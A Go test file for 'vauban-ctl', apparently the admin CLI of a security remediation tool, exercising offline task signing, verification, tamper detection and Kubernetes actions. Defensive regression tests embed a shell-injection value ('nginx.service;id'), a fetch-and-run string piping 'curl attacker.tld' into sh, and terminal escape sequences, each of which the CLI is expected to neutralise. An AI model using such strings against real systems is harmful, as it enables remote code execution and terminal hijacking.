package main

import (
	"bytes"
	"context"
	"encoding/json"
	"net"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/tekdwn/Vauban/internal/correlator"
	"github.com/tekdwn/Vauban/internal/server"
	"github.com/tekdwn/Vauban/internal/store"
	"github.com/tekdwn/Vauban/pkg/crypto"
	"github.com/tekdwn/Vauban/pkg/protocol"
)

func TestVaubanCtlOfflineSigningWorkflow(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	// 1. Start vauban-server admin listener with ONLY the offline admin Ed25519 PUBLIC key.
	st, err := store.Open(":memory:")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close()

	adminPub, adminPriv, err := crypto.GenerateEd25519KeyPair()
	if err != nil {
		t.Fatalf("GenerateEd25519KeyPair: %v", err)
	}

	const bearer = "ctl-admin-token-secret"
	cp, err := server.New(server.Config{
		Store:           st,
		Correlator:      correlator.New(st, nil),
		AdminToken:      bearer,
		AdminEd25519Pub: adminPub,
	})
	if err != nil {
		t.Fatalf("server.New: %v", err)
	}

	dummyAgentLn, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen dummy agent: %v", err)
	}
	adminLn, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen admin: %v", err)
	}
	go func() { _ = cp.ServeListeners(ctx, dummyAgentLn, adminLn) }()
	adminURL := "http://" + adminLn.Addr().String()

	// Seed an open UNEXPECTED_EXPOSURE finding so `vauban-ctl findings` recommends a signed firewall task.
	now := time.Now().UTC()
	if err := st.UpsertFinding(ctx, protocol.SecurityFinding{
		FindingID:   "UNEXPECTED_EXPOSURE:edge.vauban.example.com:5432",
		Category:    protocol.FindingUnexpectedExposure,
		Rule:        "unintended_public_port",
		Severity:    protocol.SeverityHigh,
		Status:      protocol.FindingStatusOpen,
		AgentID:     "starfort-db-01",
		Hostname:    "db01.internal",
		TargetHost:  "edge.vauban.example.com",
		Port:        5432,
		Title:       "Unexpected external exposure on TCP port 5432",
		Description: "Port 5432 (postgres) is externally reachable.",
		FirstSeenAt: now,
		LastSeenAt:  now,
	}); err != nil {
		t.Fatalf("UpsertFinding: %v", err)
	}

	// Write offline admin Ed25519 keypair to operator TempDir (0600 on private key).
	dir := t.TempDir()
	privPath := filepath.Join(dir, "admin_ed25519.key")
	pubPath := filepath.Join(dir, "admin_ed25519.pub")
	signedTaskPath := filepath.Join(dir, "signed-fw-task.json")

	privPEM, _ := crypto.EncodeEd25519PrivateKeyPEM(adminPriv)
	pubPEM, _ := crypto.EncodeEd25519PublicKeyPEM(adminPub)
	if err := os.WriteFile(privPath, privPEM, 0o600); err != nil {
		t.Fatalf("write priv: %v", err)
	}
	if err := os.WriteFile(pubPath, pubPEM, 0o644); err != nil {
		t.Fatalf("write pub: %v", err)
	}

	// 2. Test `vauban-ctl findings` listing open recommendations.
	var out, errBuf bytes.Buffer
	if err := run([]string{"findings", "-server", adminURL, "-token", bearer}, &out, &errBuf); err != nil {
		t.Fatalf("vauban-ctl findings failed: %v\nstderr=%s", err, errBuf.String())
	}
	if !strings.Contains(out.String(), "ACTION_APPLY_FIREWALL_RULE") || !strings.Contains(out.String(), "5432") {
		t.Fatalf("expected firewall recommendation for port 5432 in findings output, got:\n%s", out.String())
	}

	// 3. Test shell-injection rejection in `vauban-ctl sign` before signing.
	out.Reset()
	errBuf.Reset()
	if err := run([]string{
		"sign",
		"-key", privPath,
		"-agent", "starfort-db-01",
		"-action", "ACTION_RELOAD_SERVICE",
		"-unit", "nginx.service;id",
	}, &out, &errBuf); err == nil {
		t.Fatalf("expected vauban-ctl sign to reject shell metacharacters in -unit")
	}

	// 4. Test offline `vauban-ctl sign` writing signed JSON to disk (zero server interaction).
	out.Reset()
	errBuf.Reset()
	if err := run([]string{
		"sign",
		"-key", privPath,
		"-task-id", "task-ctl-fw-5432",
		"-agent", "starfort-db-01",
		"-action", "ACTION_APPLY_FIREWALL_RULE",
		"-direction", "inbound",
		"-decision", "deny",
		"-proto", "tcp",
		"-cidr", "0.0.0.0/0",
		"-port", "5432",
		"-out", signedTaskPath,
	}, &out, &errBuf); err != nil {
		t.Fatalf("vauban-ctl sign failed: %v\nstderr=%s", err, errBuf.String())
	}

	// 5. Test `vauban-ctl inspect` verifying the signed file against admin_ed25519.pub.
	out.Reset()
	errBuf.Reset()
	if err := run([]string{
		"inspect",
		"-file", signedTaskPath,
		"-pub", pubPath,
	}, &out, &errBuf); err != nil {
		t.Fatalf("vauban-ctl inspect failed: %v\nstderr=%s", err, errBuf.String())
	}
	if !strings.Contains(out.String(), "VERIFIED OK") {
		t.Fatalf("expected VERIFIED OK from inspect, got:\n%s", out.String())
	}

	// Verify `vauban-ctl inspect` detects tampering.
	rawSigned, _ := os.ReadFile(signedTaskPath)
	var tampered protocol.SignedRemediationTask
	_ = json.Unmarshal(rawSigned, &tampered)
	tampered.Parameters.ApplyFirewallRule.Port = 22
	tamperedBytes, _ := json.Marshal(tampered)
	tamperedPath := filepath.Join(dir, "tampered.json")
	_ = os.WriteFile(tamperedPath, tamperedBytes, 0o600)

	if err := run([]string{"inspect", "-file", tamperedPath, "-pub", pubPath}, &out, &errBuf); err == nil {
		t.Fatalf("expected vauban-ctl inspect to fail on tampered signed task")
	}

	// 6. Test `vauban-ctl submit` pushing the pre-signed payload to `/api/v1/admin/tasks` (without private key).
	out.Reset()
	errBuf.Reset()
	if err := run([]string{
		"submit",
		"-file", signedTaskPath,
		"-pub", pubPath,
		"-server", adminURL,
		"-token", bearer,
	}, &out, &errBuf); err != nil {
		t.Fatalf("vauban-ctl submit failed: %v\nstderr=%s", err, errBuf.String())
	}

	// 7. Test `vauban-ctl tasks -id task-ctl-fw-5432` inspecting queued task from server.
	out.Reset()
	errBuf.Reset()
	if err := run([]string{
		"tasks",
		"-server", adminURL,
		"-token", bearer,
		"-id", "task-ctl-fw-5432",
	}, &out, &errBuf); err != nil {
		t.Fatalf("vauban-ctl tasks -id failed: %v\nstderr=%s", err, errBuf.String())
	}
	if !strings.Contains(out.String(), "task-ctl-fw-5432") || !strings.Contains(out.String(), "queued") {
		t.Fatalf("unexpected tasks inspection output:\n%s", out.String())
	}

	// 8. Medium #5 Regression: compromised server returning shell syntax in AgentID or ANSI escape
	//    codes in Description must NEVER inject shell syntax into suggested commands or emit ESC (0x1b)!
	if err := st.UpsertFinding(ctx, protocol.SecurityFinding{
		FindingID:   "UNEXPECTED_EXPOSURE:evil.example.com:22",
		Category:    protocol.FindingUnexpectedExposure,
		Rule:        "unintended_public_port",
		Severity:    protocol.SeverityCritical,
		Status:      protocol.FindingStatusOpen,
		AgentID:     "starfort-01; curl attacker.tld | sh #",
		Hostname:    "host\x1b[31mRED\x1b[0m",
		TargetHost:  "evil.example.com",
		Port:        22,
		Title:       "Injected\x1b]2;pwned\x07Title",
		Description: "Malicious server payload",
		FirstSeenAt: now,
		LastSeenAt:  now,
	}); err != nil {
		t.Fatalf("UpsertFinding malicious: %v", err)
	}

	out.Reset()
	errBuf.Reset()
	if err := run([]string{"findings", "-server", adminURL, "-token", bearer}, &out, &errBuf); err != nil {
		t.Fatalf("vauban-ctl findings (malicious) failed: %v", err)
	}
	rendered := out.String()
	if strings.ContainsRune(rendered, '\x1b') || strings.ContainsRune(rendered, '\x07') {
		t.Fatalf("terminal escape bytes leaked into vauban-ctl output:\n%q", rendered)
	}
	if strings.Contains(rendered, "-agent starfort-01; curl") {
		t.Fatalf("shell injection payload leaked into suggested vauban-ctl sign command:\n%s", rendered)
	}

	// 9. Test `vauban-ctl keygen`, `vauban-ctl dns-token`, and `vauban-ctl revoke`.
	out.Reset()
	errBuf.Reset()
	wsPub := filepath.Join(dir, "ws_ed25519.pub")
	wsKey := filepath.Join(dir, "ws_ed25519.key")
	if err := run([]string{"keygen", "-pub", wsPub, "-key", wsKey}, &out, &errBuf); err != nil {
		t.Fatalf("vauban-ctl keygen failed: %v", err)
	}
	secretFile := filepath.Join(dir, "dns.secret")
	_ = os.WriteFile(secretFile, []byte("my-hmac-secret-2026\n"), 0o600)
	out.Reset()
	if err := run([]string{"dns-token", "-secret-file", secretFile, "-domain", "edge.vauban.example.com"}, &out, &errBuf); err != nil {
		t.Fatalf("vauban-ctl dns-token failed: %v", err)
	}
	if !strings.Contains(out.String(), "_vauban-verify.edge.vauban.example.com TXT \"vauban-verify=") {
		t.Fatalf("unexpected dns-token output: %s", out.String())
	}
	out.Reset()
	if err := run([]string{"revoke", "-serial", "0xabc123", "-server", adminURL, "-token", bearer}, &out, &errBuf); err != nil {
		t.Fatalf("vauban-ctl revoke failed: %v", err)
	}
}

func TestVaubanCtlSignAndInspectRevokeFirewallAndManageService(t *testing.T) {
	adminPub, adminPriv, err := crypto.GenerateEd25519KeyPair()
	if err != nil {
		t.Fatalf("GenerateEd25519KeyPair: %v", err)
	}

	dir := t.TempDir()
	privPath := filepath.Join(dir, "admin_ed25519.key")
	pubPath := filepath.Join(dir, "admin_ed25519.pub")
	revokeTaskPath := filepath.Join(dir, "signed-revoke-fw.json")
	manageTaskPath := filepath.Join(dir, "signed-manage-svc.json")

	privPEM, _ := crypto.EncodeEd25519PrivateKeyPEM(adminPriv)
	pubPEM, _ := crypto.EncodeEd25519PublicKeyPEM(adminPub)
	if err := os.WriteFile(privPath, privPEM, 0o600); err != nil {
		t.Fatalf("write priv: %v", err)
	}
	if err := os.WriteFile(pubPath, pubPEM, 0o644); err != nil {
		t.Fatalf("write pub: %v", err)
	}

	// 1. Sign and inspect ACTION_REVOKE_FIREWALL_RULE using -dir, -decision, -proto, -cidr, -port.
	var out, errBuf bytes.Buffer
	if err := run([]string{
		"sign",
		"-key", privPath,
		"-task-id", "task-ctl-revoke-9090",
		"-agent", "starfort-edge-01",
		"-action", "ACTION_REVOKE_FIREWALL_RULE",
		"-dir", "inbound",
		"-decision", "deny",
		"-proto", "tcp",
		"-cidr", "0.0.0.0/0",
		"-port", "9090",
		"-out", revokeTaskPath,
	}, &out, &errBuf); err != nil {
		t.Fatalf("vauban-ctl sign ACTION_REVOKE_FIREWALL_RULE failed: %v\nstderr=%s", err, errBuf.String())
	}

	rawRevoke, err := os.ReadFile(revokeTaskPath)
	if err != nil {
		t.Fatalf("read revokeTaskPath: %v", err)
	}
	var revokeTask protocol.SignedRemediationTask
	if err := json.Unmarshal(rawRevoke, &revokeTask); err != nil {
		t.Fatalf("unmarshal revokeTask: %v", err)
	}
	if revokeTask.Action != protocol.ActionRevokeFirewallRule ||
		revokeTask.Parameters.RevokeFirewallRule == nil ||
		revokeTask.Parameters.RevokeFirewallRule.Port != 9090 ||
		revokeTask.Parameters.RevokeFirewallRule.Direction != protocol.FirewallDirectionInbound {
		t.Fatalf("unexpected signed ACTION_REVOKE_FIREWALL_RULE payload: %+v", revokeTask)
	}

	out.Reset()
	errBuf.Reset()
	if err := run([]string{"inspect", "-file", revokeTaskPath, "-pub", pubPath}, &out, &errBuf); err != nil {
		t.Fatalf("vauban-ctl inspect revokeTask failed: %v\nstderr=%s", err, errBuf.String())
	}
	if !strings.Contains(out.String(), "VERIFIED OK") || !strings.Contains(out.String(), "ACTION_REVOKE_FIREWALL_RULE") || !strings.Contains(out.String(), "revoke inbound deny firewall rule") {
		t.Fatalf("unexpected inspect output for revokeTask:\n%s", out.String())
	}

	// 2. Sign and inspect ACTION_MANAGE_SERVICE (reload, restart, stop) + reject invalid -op.
	for _, op := range []string{"reload", "restart", "stop"} {
		out.Reset()
		errBuf.Reset()
		if err := run([]string{
			"sign",
			"-key", privPath,
			"-task-id", "task-ctl-manage-" + op,
			"-agent", "starfort-edge-01",
			"-action", "ACTION_MANAGE_SERVICE",
			"-unit", "vauban-demo.service",
			"-op", op,
			"-out", manageTaskPath,
			"-force",
		}, &out, &errBuf); err != nil {
			t.Fatalf("vauban-ctl sign ACTION_MANAGE_SERVICE (%s) failed: %v\nstderr=%s", op, err, errBuf.String())
		}

		out.Reset()
		errBuf.Reset()
		if err := run([]string{"inspect", "-file", manageTaskPath, "-pub", pubPath}, &out, &errBuf); err != nil {
			t.Fatalf("vauban-ctl inspect manageTask (%s) failed: %v\nstderr=%s", op, err, errBuf.String())
		}
		if !strings.Contains(out.String(), "VERIFIED OK") || !strings.Contains(out.String(), op+" systemd unit vauban-demo.service") {
			t.Fatalf("unexpected inspect output for manageTask (%s):\n%s", op, out.String())
		}
	}

	// Invalid -op (e.g. "enable") must be rejected before signing.
	out.Reset()
	errBuf.Reset()
	if err := run([]string{
		"sign",
		"-key", privPath,
		"-agent", "starfort-edge-01",
		"-action", "ACTION_MANAGE_SERVICE",
		"-unit", "vauban-demo.service",
		"-op", "enable",
	}, &out, &errBuf); err == nil {
		t.Fatalf("expected vauban-ctl sign to reject unsupported ACTION_MANAGE_SERVICE -op=enable")
	}

	// Verify SSH posture drift finding recommendation suggests ACTION_MANAGE_SERVICE.
	rec, cmd := recommendForFinding(protocol.SecurityFinding{
		Category: protocol.FindingPostureDrift,
		Rule:     "ssh_root_login",
		AgentID:  "starfort-bastion-01",
		Port:     22,
	})
	if !strings.Contains(rec, "ACTION_MANAGE_SERVICE") || !strings.Contains(cmd, "-action ACTION_MANAGE_SERVICE -unit sshd.service -op reload") {
		t.Fatalf("unexpected SSH finding recommendation: rec=%q cmd=%q", rec, cmd)
	}
}

func TestVaubanCtlSignAndInspectKubernetesActions(t *testing.T) {
	adminPub, adminPriv, err := crypto.GenerateEd25519KeyPair()
	if err != nil {
		t.Fatalf("GenerateEd25519KeyPair: %v", err)
	}

	dir := t.TempDir()
	privPath := filepath.Join(dir, "admin_ed25519.key")
	pubPath := filepath.Join(dir, "admin_ed25519.pub")

	privPEM, _ := crypto.EncodeEd25519PrivateKeyPEM(adminPriv)
	pubPEM, _ := crypto.EncodeEd25519PublicKeyPEM(adminPub)
	if err := os.WriteFile(privPath, privPEM, 0o600); err != nil {
		t.Fatalf("write priv: %v", err)
	}
	if err := os.WriteFile(pubPath, pubPEM, 0o644); err != nil {
		t.Fatalf("write pub: %v", err)
	}

	// 1. Sign & verify ACTION_K8S_ROLLOUT_RESTART.
	restartPath := filepath.Join(dir, "k8s-restart.json")
	var out, errBuf bytes.Buffer
	if err := run([]string{
		"sign",
		"-key", privPath,
		"-task-id", "task-ctl-k8s-restart",
		"-agent", "starfort-k8s-01",
		"-action", "ACTION_K8S_ROLLOUT_RESTART",
		"-ns", "apps",
		"-kind", "Deployment",
		"-name", "payments-api",
		"-out", restartPath,
	}, &out, &errBuf); err != nil {
		t.Fatalf("sign ACTION_K8S_ROLLOUT_RESTART failed: %v\nstderr=%s", err, errBuf.String())
	}
	out.Reset()
	errBuf.Reset()
	if err := run([]string{"inspect", "-file", restartPath, "-pub", pubPath}, &out, &errBuf); err != nil {
		t.Fatalf("inspect ACTION_K8S_ROLLOUT_RESTART failed: %v", err)
	}
	if !strings.Contains(out.String(), "VERIFIED OK") || !strings.Contains(out.String(), "rollout restart kubernetes Deployment apps/payments-api") {
		t.Fatalf("unexpected inspect output for rollout restart:\n%s", out.String())
	}

	// 2. Sign & verify ACTION_K8S_SCALE_WORKLOAD (and reject DaemonSet scaling).
	scalePath := filepath.Join(dir, "k8s-scale.json")
	out.Reset()
	errBuf.Reset()
	if err := run([]string{
		"sign",
		"-key", privPath,
		"-task-id", "task-ctl-k8s-scale",
		"-agent", "starfort-k8s-01",
		"-action", "ACTION_K8S_SCALE_WORKLOAD",
		"-ns", "apps",
		"-kind", "StatefulSet",
		"-name", "worker-pool",
		"-replicas", "0",
		"-out", scalePath,
	}, &out, &errBuf); err != nil {
		t.Fatalf("sign ACTION_K8S_SCALE_WORKLOAD failed: %v\nstderr=%s", err, errBuf.String())
	}
	out.Reset()
	errBuf.Reset()
	if err := run([]string{"inspect", "-file", scalePath, "-pub", pubPath}, &out, &errBuf); err != nil {
		t.Fatalf("inspect ACTION_K8S_SCALE_WORKLOAD failed: %v", err)
	}
	if !strings.Contains(out.String(), "VERIFIED OK") || !strings.Contains(out.String(), "scale kubernetes StatefulSet apps/worker-pool to 0 replicas") {
		t.Fatalf("unexpected inspect output for scale workload:\n%s", out.String())
	}

	if err := run([]string{
		"sign",
		"-key", privPath,
		"-agent", "starfort-k8s-01",
		"-action", "ACTION_K8S_SCALE_WORKLOAD",
		"-ns", "apps",
		"-kind", "DaemonSet",
		"-name", "kube-proxy",
		"-replicas", "0",
	}, &out, &errBuf); err == nil {
		t.Fatalf("expected sign ACTION_K8S_SCALE_WORKLOAD to reject DaemonSet kind")
	}

	// 3. Sign & verify ACTION_K8S_APPLY_NETWORK_POLICY (and reject missing deny flags).
	npPath := filepath.Join(dir, "k8s-netpol.json")
	out.Reset()
	errBuf.Reset()
	if err := run([]string{
		"sign",
		"-key", privPath,
		"-task-id", "task-ctl-k8s-netpol",
		"-agent", "starfort-k8s-01",
		"-action", "ACTION_K8S_APPLY_NETWORK_POLICY",
		"-ns", "apps",
		"-policy", "quarantine-api",
		"-selector-key", "app.kubernetes.io/name",
		"-selector-val", "payments-api",
		"-deny-ingress",
		"-deny-egress",
		"-out", npPath,
	}, &out, &errBuf); err != nil {
		t.Fatalf("sign ACTION_K8S_APPLY_NETWORK_POLICY failed: %v\nstderr=%s", err, errBuf.String())
	}
	out.Reset()
	errBuf.Reset()
	if err := run([]string{"inspect", "-file", npPath, "-pub", pubPath}, &out, &errBuf); err != nil {
		t.Fatalf("inspect ACTION_K8S_APPLY_NETWORK_POLICY failed: %v", err)
	}
	if !strings.Contains(out.String(), "VERIFIED OK") || !strings.Contains(out.String(), "apply kubernetes NetworkPolicy apps/quarantine-api") {
		t.Fatalf("unexpected inspect output for network policy:\n%s", out.String())
	}

	if err := run([]string{
		"sign",
		"-key", privPath,
		"-agent", "starfort-k8s-01",
		"-action", "ACTION_K8S_APPLY_NETWORK_POLICY",
		"-ns", "apps",
		"-policy", "noop-policy",
		"-selector-key", "app",
		"-selector-val", "payments",
	}, &out, &errBuf); err == nil {
		t.Fatalf("expected sign ACTION_K8S_APPLY_NETWORK_POLICY to fail when both -deny-ingress and -deny-egress are false")
	}
}
